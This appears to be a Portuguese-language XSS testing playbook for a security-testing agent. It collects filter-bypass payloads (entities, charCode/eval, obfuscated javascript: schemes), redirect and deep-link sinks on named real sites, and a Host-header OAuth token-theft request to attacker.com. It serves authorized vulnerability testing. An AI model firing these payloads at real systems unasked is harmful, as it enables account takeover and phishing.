---
title: XSS — Ofuscação de payload e esquemas perigosos
tags: [xss, ofuscacao, entities, charcodes, javascript-scheme, redirect, oauth, deeplink, filter-bypass]
upstream: hexbrainai.com (HackerOne #484434 Imgur, #487081 WordPress/BuddyPress, #1804177 Stripe, #438240 Starbucks, #1962645 Reddit, #691611 Shopify, #770349 twitterflightschool, #341908 X/Twitter)
---

# XSS — ofuscação de payload e esquemas perigosos

> Para quando o filtro bloqueia `<>`, `javascript:`, `;`, `(` ou o esquema em si.
> Cobre encodings de **payload** e os sinks de **esquema/redirecionamento** que
> `xss-atributos-e-urls` não detalha. Para strings JS (`'`, `"`, `\`, backtick),
> use `xss-bypass-encoding-js`.

## Quando usar

- `<`/`>` removidos, mas `&`/`#` passam (entidades).
- `javascript:` bloqueado literalmente, mas o navegador decodifica entidades ou
  ignora tab/newline.
- `(`, `)`, `;`, espaço estão filtrados dentro de `javascript:`.
- Existe parâmetro de redirecionamento (`dest`, `next`, `return`, `redirect_uri`,
  `url`, `referer`, `continue`) ou deep link.

## 1. Entidades HTML para driblar o filtro de `<>`

Se o filtro remove `<`/`>` **antes** de o navegador decodificar entidades, envie
entidades:

```
”/>&_lt;_script>alert(93471)&_lt;/scr_ipt&gt”/>
```

(remova os `_`). O servidor vê `&lt;`/`&gt;` (não bloqueia) e o navegador renderiza
`<script>`. Também funciona `&#60;`/`&#x3c;` (Imgur).

## 2. `javascript:` sem aspas, parênteses ou espaços

### 2.1. charCodes + `eval`

Quando o `src` de um `javascript:` não aceita espaços/aspas:

```html
<iframe src=javascript:eval(String.fromCharCode.apply(null,[108,101,116,32,116,101,115,116,61,49,50,51,59,97,108,101,114,116,40,116,101,115,116,41,59])) width=0 height=0 style=display:none;></iframe>
```

Gere o array com Python:

```python
print(list("let test=123;alert(test);".encode()))
```

(BuddyPress: `src` sem espaços/aspas + `String.fromCharCode`.)

### 2.2. `javascript://%0a` (comentário de linha)

```
javascript://%0aalert(93471)
```

`//` inicia comentário e `%0a` (newline) encerra → `alert(93471)` executa. Útil
quando a app prefixa/valida só o começo da URL (Stripe).

### 2.3. Sem parênteses

```
javascript:alert`93471`
javascript:top['al'+'ert'](93471)
```

## 3. Esquema ofuscado (tab/newline/entidades)

WAFs bloqueiam `javascript:` literal mas o parser do navegador normaliza
controles. Starbucks (`ReturnUrl`):

```
%19Jav%09asc%09ript%3ahttps%20%3a%2f%2fwww%2estarbucks%2ecom%2f%250Aalert%2528document.domain%2529
```

Ideias:

- `jav&#x09;ascript:` / `java\tscript:` / `java\nscript:` (`%09`, `%0a`, `%0d`,
  `%19`).
- Duplo decode: `%25` → `%` quando há decodificação em duas camadas.
- Combine com `xss-bypass-encoding-js` se o contexto for string JS.

## 4. Redirecionamento, OAuth e deep links

Parâmetros de redirect são sinks: se não validam o esquema, aceitam `javascript:`
— muitas vezes **só após o login**, o que aumenta a taxa de sucesso.

```
https://accounts.reddit.com/?dest=javascript:alert(93471)
https://ALVO/oauth?redirect_uri=javascript:alert(93471)
https://ALVO/student/award/1?referer=javascript:alert(93471)
```

- Reddit: `dest` executava após o login.
- Shopify: `google_apps_uri=javascript:prompt(document.domain)` no "Login com
  Google".
- twitterflightschool: `referer` usado como `href` de botão "fechar" (um clique).
- inDrive: `redirect="><img src=x onerror=alert(1)>`.

### 4.1. Deep link e quebra de parser

Deep links (`text`, `url`, `redirect`, `next`) podem ser inseridos em `<a>`/
`<iframe>` ou processados por WebView. No Twitter, o `text` de um DM deeplink
aceitava uma sequência que quebrava o parser:

```
%3C%3C/%3Cx%3E/script/test000%3E%3C%3C/%3Cx%3Esvg%20onload%3Dalert%28%29%3E%3C/%3E%3Cscript%3E1%3C%5Cx%3E2
```

Resultado: HTML arbitrário em `twitter.com` (CSP bloqueava JS; phishing ainda
valia). Teste parsers de deeplink com `<`, `<<`, `</x>`, `\x`, `/`.

### 4.2. `Host` header → OAuth (adjacente)

```
GET /i/twitter/login?csrf=... HTTP/1.1
Host: attacker.com/www.periscope.tv
```

A resposta gera `meta refresh` para o OAuth com `oauth_token`; ao autorizar, o
verifier vai para o atacante → ATO. Não é XSS clássico, mas é o mesmo "sink de
redirecionamento".

## 5. Checklist

- [ ] Entidades HTML (`&lt;`, `&#60;`) quando `<>` é filtrado.
- [ ] charCodes + `eval` quando espaço/aspas bloqueados em `javascript:`.
- [ ] `javascript://%0a` e esquema com tab/newline/entidades.
- [ ] Duplo URL-decode.
- [ ] Params de redirect/OAuth/deep link com `javascript:` (teste o fluxo
  pós-login).
- [ ] `Host`/`X-Forwarded-Host` em fluxos OAuth.
- [ ] Deep link com quebra de parser (`<<`, `</x>`, `\x`).

## Evidência mínima (`record_finding`)

- `evidence`: HTML renderizado/redirecionamento com o esquema perigoso, e o
  encoding exato usado (raw, `%09`, `%255c`).
- `control_evidence`: o mesmo parâmetro com destino `https://` legítimo.
- `impact`: se exige clique/login, declare o fluxo completo.

## Cobertura (`record_coverage`)

- `entidades` — `&lt;`/`&#60;` passam?
- `charcodes` — `javascript:` sem espaço/aspas?
- `scheme-ofuscado` — tab/newline/duplo decode?
- `redirect-sink` — param de redirect aceita `javascript:`?
- `deeplink` — parser quebrado?

## Falsos positivos e kill signals

- `javascript:` refletido mas o destino é usado como **texto** ou o link não é
  clicável.
- WAF bloqueia o payload **antes** do app (não é bypass se nada executa) —
  registre a limitação.
- Redirect aceita só caminho relativo interno (`/path`) → sem XSS.
- Entidades decodificadas **duas** vezes pelo servidor e re-escapadas no HTML
  final.

## Orçamento e parada

- Teste o esquema em **um** parâmetro; se o app valida allowlist, não repita.
- Entidades e charCodes são baratos; esgote-os antes de caçar bypass de WAF.
- Se o redirect só aceita `https` e há validação server-side, registre e siga.
